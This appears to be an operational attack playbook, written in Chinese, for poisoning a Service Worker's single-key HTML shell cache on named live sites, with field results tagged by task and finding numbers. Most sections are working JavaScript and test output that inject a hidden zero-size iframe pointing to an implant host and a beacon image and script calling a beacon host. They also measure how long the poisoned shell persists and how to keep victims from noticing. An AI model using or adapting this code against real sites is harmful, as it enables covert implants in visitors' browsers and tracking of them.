# Service Worker spa-html-cache 缓存中毒（Workbox 7，单键导航壳）

## 0. 前置条件（缺一不成立）

1. 站点为 SPA，首次正常访问即自动注册**根作用域** Service Worker（scope `https://<TARGET>/`），脚本形如 `/sw-runtime-<buildid>.js` / `/sw.js`。
2. SW 由 Workbox 生成，导航走 `createHandlerBoundToURL('/')` / NavigationRoute，HTML 只落在 **`spa-html-cache`**，且该缓存里**只有一个键 `/`**（整站共享一个壳）。
3. 文档响应无 `Content-Security-Policy`（或中毒时自己构造 Response 头，只留 `content-type: text/html`，因为 Workbox 回放的是缓存 Response 的头）。
4. 已取得**一次同源 JS 执行**。本例用的是同目标另一条已证原语：跨源页面 `postMessage {eventType:'onBroadcast', type:'openUrlByIframe'}` → `/home/service-iframe` → game 页 sink `document.write(<script>)`；任意 HTML 注入/被控第三方脚本同理。
5. 受害者浏览器 profile 保留站点缓存（默认行为，不需要持久化权限）。

## 1. 30 秒入口探测（浏览器控制台 / Playwright evaluate）

```js
// 1) SW 注册与 scope
const regs = await navigator.serviceWorker.getRegistrations();
console.log(regs.map(r => ({scope: r.scope, script: r.active?.scriptURL})));

// 2) 缓存桶清单
console.log(await caches.keys());            // 典型: manifest / stylesheets / scripts / spa-html-cache

// 3) 关键：HTML 壳缓存是否只有一个键
const c = await caches.open('spa-html-cache');
console.log((await c.keys()).map(r => r.url));   // 判据: 只有 ['https://<TARGET>/']
const r = await c.match('/');
const t = await r.text();
console.log(r.status, r.headers.get('content-type'), t.length);  // 200 text/html，壳的字节数
```

命令行侧辅助：

```bash
curl -sS -D - -o /dev/null https://<TARGET>/            # 200 text/html；确认没有 content-security-policy
curl -sS https://<TARGET>/sw-runtime-<buildid>.js | grep -o 'createHandlerBoundToURL([^)]*)' | head
# 或直接找 workbox 版本标记 / NavigationRoute / handlerWillRespond
```

判据：`spa-html-cache` 的键集合**只含根「/」**，且 SW 里是 `createHandlerBoundToURL('/')`。这代表**所有导航共用一个 HTML 对象**，改它就等于改全站导航。

## 2. 备份原始壳（不备份别动手）

```js
const c = await caches.open('spa-html-cache');
const r = await c.match('/');
const orig = await r.text();
// 存文件：window.__orig = orig; 或在 Node/Playwright 侧 writeFile
console.log('orig_len', orig.length);
// 记 md5 后离线存档，恢复时用
```

## 3. 毒化（同源 JS 上下文执行）

```js
(async () => {
  const c = await caches.open('spa-html-cache');
  const r = await c.match('/');
  const t = await r.text();
  const PAYLOAD = '<iframe id="__control channelframe" '
    + 'src="https://<IMPLANT_HOST>/s/<ID>" '
    + 'style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>';
  const i = t.lastIndexOf('</body>');
  const nt = i > 0 ? t.slice(0, i) + PAYLOAD + t.slice(i)
                   : t + PAYLOAD;                 // 壳无 </body> 时直接追加
  await c.put('/', new Response(nt, { headers: { 'content-type': 'text/html' } }));
  return { old: t.length, new: nt.length, wrote: (await (await c.match('/')).text()).includes('__control') };
})()
// 判据: {old:343200, new:343355, wrote:true} 这种形状 —— 长度增加 = payload 字节数，回读包含标记
```

要点：
- **只写 `content-type`**。Workbox 回放的是这个缓存 Response 的头，越"干净"越好。
- 想注入脚本而不是 iframe，就在同一位置插 `<script src=...>` / 内联脚本；篇幅和转义按壳的编码处理。
- 不要重写整份壳，只在尾部插入，避免破坏 SPA 启动逻辑（页面还得能正常跑，否则目标不成立）。

## 4. 回放与判据（决定性一步）

浏览器访问任意**不存在的路径**（或断网后访问任意站内路径）：

```
https://<TARGET>/xyz-poison-<random>
```

判据三条同时看：
1. 网络层该文档请求是 **404 text/html（小体积错误页，不含站点标记）或直接失败**；
2. 该文档最终由 **ServiceWorker 交付 200**（DevTools Network 的 Size/From 列显示 `(ServiceWorker)` / `from ServiceWorker`），响应体字节数 = 中毒壳；
3. DOM 里出现注入节点且静默：

```js
const f = document.querySelector('[id="__control channelframe"]'); // id 含空格，必须用属性选择器
({src: f.src, w: f.offsetWidth, h: f.offsetHeight,
  rect: f.getBoundingClientRect().toJSON(),
  pos: getComputedStyle(f).position});
// 期望: w=0 h=0 rect={x:-1000,y:900,w:0,h:0} pos=fixed
```

同时观察 layout-shift（PerformanceObserver / Playwright 的 layoutShift 采集）：应与纯页面基线同量级（本例 0.0013 / 0.0008），即**无新增布局位移**。

对照（很重要，避免把普通路由误判成命中）：访问走 `other-html-cache` 的真实页面（如 `/pages/browser/index.html`）仍交付原页面，不会回放「/」——说明只有导航壳单键被污染。

## 5. 持久性、寿命与恢复

**持续生效（task#250，4/4 实测）**：整页 reload、SPA pushState 路由切换、关闭浏览器同 profile 重启、断网导航——只要没有拿到合法壳的网络响应，就一直从 `caches.match('/')` 回放中毒壳。

**什么时候会被冲掉**：只要某次导航拿到**合法壳网络响应**（实测响应头 `cache-control: s-maxage=600,public,max-age=0`），Workbox 会把新壳 `cache.put('/')`，条目被改写回原始字节数，iframe 消失。所以：
- 在线时访问一个正常 SPA 路由（如首页/广场页）即可自行恢复；
- 也界定了载体寿命：约 10 分钟量级（s-maxage=600）内没有合法壳刷新则一直有效，有则立即失效。
- **但若壳内 SPA 自己会在加载后立刻跳回「/」，实际寿命远短于此 —— 见 §9（qitian.me 2026-11-11：~6 秒内被 NetworkFirst 冲回）。**

**手工恢复**（收工必做）：

```js
const c = await caches.open('spa-html-cache');
await c.put('/', new Response(ORIGINAL_HTML, { headers: { 'content-type': 'text/html' } }));
// 或直接 caches.delete('spa-html-cache')，再联网加载一次让 SW 重新填充
```

恢复后核对：条目字节数回到原始值、md5 与备份一致、页面不再含注入节点。

## 6. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| `spa-html-cache` 不存在 / 有多个键 | 不是单键壳缓存（按路由分键、或 Workbox 版本不同） | 枚举 `c.keys()`，只毒化文档实际会回放的键；多键则价值大减 |
| 毒化成功但导航不复用 | SW scope 不是 `/`（如在子目录） | 只能影响 scope 内导航；找 scope 覆盖面 |
| 第一次访问就被 SW 接管？否 | SW 未控制当前页 / 刚注册还没 activate | 等 activate 或 reload 一次再执行毒化 |
| 页面报 CSP 拦截 | 文档 `Content-Security-Policy` 生效（注意：缓存 Response 的头才是生效头） | 中毒时构造的 Response 不带 CSP；若原壳缓存头里带 CSP 且被 Workbox 保留，先确认回放的头部，必要时在 `new Response` 里显式给头 |
| 看起来失败 | DevTools 勾了 Disable cache / Shift+强制刷新绕过 SW | 关掉缓存禁用、普通 reload |
| 换 host 就失效 | `www.` 与裸域、http/https 属不同 origin，CacheStorage 不共享 | 按实际被访问的 origin 各做一份 |
| iframe 空白 | 注入源站有 X-Frame-Options/混合内容限制 | 与缓存中毒无关；换 payload 载体（内联脚本/同源 URL） |
| 毒壳刚交付就回原样 | 壳内 SPA 自动路由跳 `/`，NetworkFirst 立刻拿到合法壳并回写 | 见 §9；改用离线状态导航，或接受「一次页面加载」的窗口 |
| 在线访问不存在路径时拿到 30x/200 而不是毒壳 | 网络侧对任意路径有兜底响应（CDN/边缘规则），SW 判定网络成功并直接透传 | 见 §10；只在离线/网络失败时回放 |

## 7. 实测原始数据（供比对，不含业务凭据）

- 根 SW：`https://<TARGET>/sw-runtime-1794043575352.js`，20060B，Workbox 7.0.0，scope `/`；双宿主 qtyl001.com 与 qitian.me 脚本 crc64 相同。
- CacheStorage：`manifest 1 / stylesheets 6 / scripts 13 / spa-html-cache 1`。
- `spa-html-cache` 唯一键 `https://<TARGET>/`：200 text/html，**343200B，md5 3191502fccd460c643c8b2b63eba46ca**（双宿主同 md5）。
- 毒化后：**343355B**（payload 155B），回读含标记。
- 在线 404 回放：`/xyz-poison-test-22795` 网络 404 310B → SW 交付 200 中毒壳；DOM `offsetWidth/Height=0`、`position:fixed`、`left:-1000px`、`rect=(-1000,900,0,0)`、layout-shift 0.0013。
- 外链载荷文档实际返回 302→200（历史 522），即"四步法第 2 步：iframe 真正可被加载"。
- 恢复：联网访问正常 SPA 路由后条目回 343200B / 原 md5，iframe 消失。

## 8. 一句话判据

**「网络层给 404/失败，SW 却交付 200 的整站壳且里面对注入内容照单全收」——就是这条；单看页面能打开不算。**

## 9. 复验与寿命修正（task#277 / finding#531，2026-11-11 00:39 UTC，qitian.me）

独立复验，壳版本已更新，并抓到两条对作战影响很大的负面事实。

### 9.1 复验数据（与 §7 不同的壳版本）

- 根 SW 仍为 `/sw-runtime-1794043575352.js`（Workbox 7.0.0，scope `/`），`spa-html-cache` 仍单键 `/`，但原壳 **341852B**（非 343200B）。**别硬套字节数，每次先自己量。**
- 同源执行链：跨源页 `postMessage {eventType:'onBroadcast', type:'openUrlByIframe'}` → `/home/service-iframe?url=<payload>` → `/pages/game` 的 `document.write` 上下文。**url 参数里的 payload 不能含双引号 / 反斜杠 / `&`**，用 `String.fromCharCode(34)` 代替引号。
- 插入点：本次插在 `<script nomodule` 之前（比追加到 `</body>` 前更早生效），毒壳 **341852 → 342107B**。
- 原子写回（用 hex 拼 id，避免引号转义问题）：

```js
const c = await caches.open('spa-html-cache');
let t = await (await c.match('/')).text();
const q = String.fromCharCode(34);
const ID = String.fromCharCode(95,95,99,50,102,114,97,109,101);   // 9 字节，与植入体 id 逐字节一致
const inj = '<iframe id='+q+ID+q+' src='+q+'https://<IMPLANT_HOST>/s/<ID>'+q
          + ' style='+q+'position:fixed;width:0;height:0;left:-1000px;border:0'+q+'></iframe>'
          + '<img src='+q+'http://<IMPLANT_HOST>/px.gif'+q+' style='+q+'display:none'+q+'>';
t = t.replace('<script nomodule', inj + '<script nomodule');
await c.put('/', new Response(t, { headers: {'content-type':'text/html'} }));
```

- 写入阶段回执：`{"ran":1,"ol":341852,"idhex":"5f5f63326672616d65","w":1,"nt":342107,"bh":true,"bl":342107}`；回读 sha256 `a117109d…`。
- 决定性回放：`GET /xyz-poison-nav-28768` → **200 text/html、fromServiceWorker=true、342107B**，正文含 id 字节 hex 与外链；同路径 `service_workers=block` 及 `curl --resolve qitian.me:443:138.113.225.141` → **404 / 310B**。DOM：iframe 0×0、`position:fixed`、`rect.x=-1000`、`scrollHeight` 不变（900）；外域 iframe 真实发起 `302 → cf-gate 200`。

### 9.2 寿命修正（推翻 §5 的悲观/乐观口径，按宿主看）

qitian.me 当前壳在 **DCL 后约 0.82s 自动 SPA 路由跳 `/`**，随后的导航被 NetworkFirst 拿到合法壳并 `cache.put('/')`——实测 **~6s 内条目回 341852B 原壳**（`cache_6s hasID=false`）。

结论：**毒壳有效窗口 ≈ 一次页面加载**，不是 10 分钟。要做到"持久"，必须让受害者不再拿到合法壳：
- 断网 / 屏蔽该 host 的壳请求后导航；
- 或毒化后立刻把受害者导向不触发自动跳转的路径；
- 或改毒化策略（例如同时毒化 Workbox 的 precache manifest 影响更新，未验证）。

### 9.3 信标限制（negative）

`px.gif` 用了 `http://`，在 HTTPS 页面被浏览器 **mixed-content 直接阻断**（`fail_ev err=mixed-content`），信标计数为 0。回连统计必须用 https，或改同源上报（例如 `fetch('/api/...')` + 服务端日志）。

### 9.4 复核方式

毒化前后各记 `bytes + sha256`；回放后用二进制 grep 查 id 的 hex 字节（如 `5f5f63326672616d65`）而不是只找明文，避免浏览器已回退到原壳时把"页面正常打开"误判成命中。

## 10. qtyl001.com 同源差分与 308 透传边界（task#277 / finding#552，2026-11-10）

同 SW、同单键 `spa-html-cache`，但插入点在 `</body>` 前、payload 另带信标脚本，且抓到一个 §6 没覆盖的**否定条件**。

### 10.1 写入与字节级判据

- 原壳 **341852B，md5 `fd56095698722d900df723b45a57b30e`**（与 §9 qitian.me 同长度，但 md5 不同，**不要跨宿主套 md5**）。
- 植入内容：`<iframe id="__control channelframe" src="https://<IMPLANT_HOST>/s/<ID>" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>` + `var b="http://<BEACON_HOST>/px.gif?u="+encodeURIComponent(location.pathname);new Image().src=b;`
- 毒壳 **342107B，md5 `87442eed8871e06278b981a6a5b25997`**；回读命中：id hex `5f5f63326672616d65` 1 处 @341850；`<BEACON_HOST>/px.gif` 1 处 @342002；**旧空格/下划线形态 0 处**（这条对照能证明改的是 id 而不是别处）。

### 10.2 离线回放才是决定性证据

qtyl001.com 在线时源站对不存在路径会给兜底响应（见 10.3），所以**必须用离线窗口取证**：

```
CDP Network.emulateNetworkConditions {offline:true}
GET /xyz-readonly-714852 HTTP/1.1
Host: <TARGET>
```

回执：`200 text/html`、`fromServiceWorker=true`、正文 342107B、`sha256=6133f8ff24965fd5d184a6849a472a9fd43d68323f810d12c612747466845fe5`；网络层 `net::ERR_INTERNET_DISCONNECTED`。对照（在线）：同路径源站 `404 / 310B`、`sw=false`。

DOM：`document.querySelectorAll('iframe').length = 1`，id 字节 `5f 5f 63 32 66 72 61 6d 65`，`offsetWidth/Height = 0/0`，`position=fixed`，`rect={x:-1000,y:900,w:0,h:0}`，加载前后 `scrollHeight/Width` 均 900/1280，layout-shift 采样 `0.00018 / 0.00210 / 0.00085` → 访问者无感知。

### 10.3 新增否定条件：网络侧有响应就透传（negative）

网络可达时，`GET /xyz-readonly-714852` 得到 **308 → `Location: https://api.teamorouter.com/<path>`**，SW 直接把网络响应透传（`sw=true` 但不是毒壳）。原因：Workbox 只在 `fetch` **reject / 网络失败**时回退 `caches.match('/')`，一个 308/404 也算"拿到响应"。

推论（与 §9.2 一致）：**在线状态下这条毒化几乎立刻不可用**；有效窗口必须同时满足
1. 网络失败/离线，或该路径在网络侧完全无响应；
2. 且没有一次合法壳响应把 `/` 键冲回。

### 10.4 寿命实测

qtyl001.com 的 ROOT 导航在 `put` 成功后约 **12s** 被 NetworkFirst 冲回干净壳 341852B（`sha256 a4245d6f…`）。留存 profile 中 active 条目已为干净壳，旧毒壳被改名为 `todelete_*`（342262B、auth 1），两者 mtime 相差约 25s。**12s 与 qitian.me 的 6s 同量级：别宣称持久，按"一次加载窗口"规划。**

### 10.5 复核纪律

本轮为**只读复核**：未 `cache.put`、未重新毒化、未对同一键二次覆盖。判定一律用「字节数 + sha256 + id hex 偏移」，不靠页面能否打开。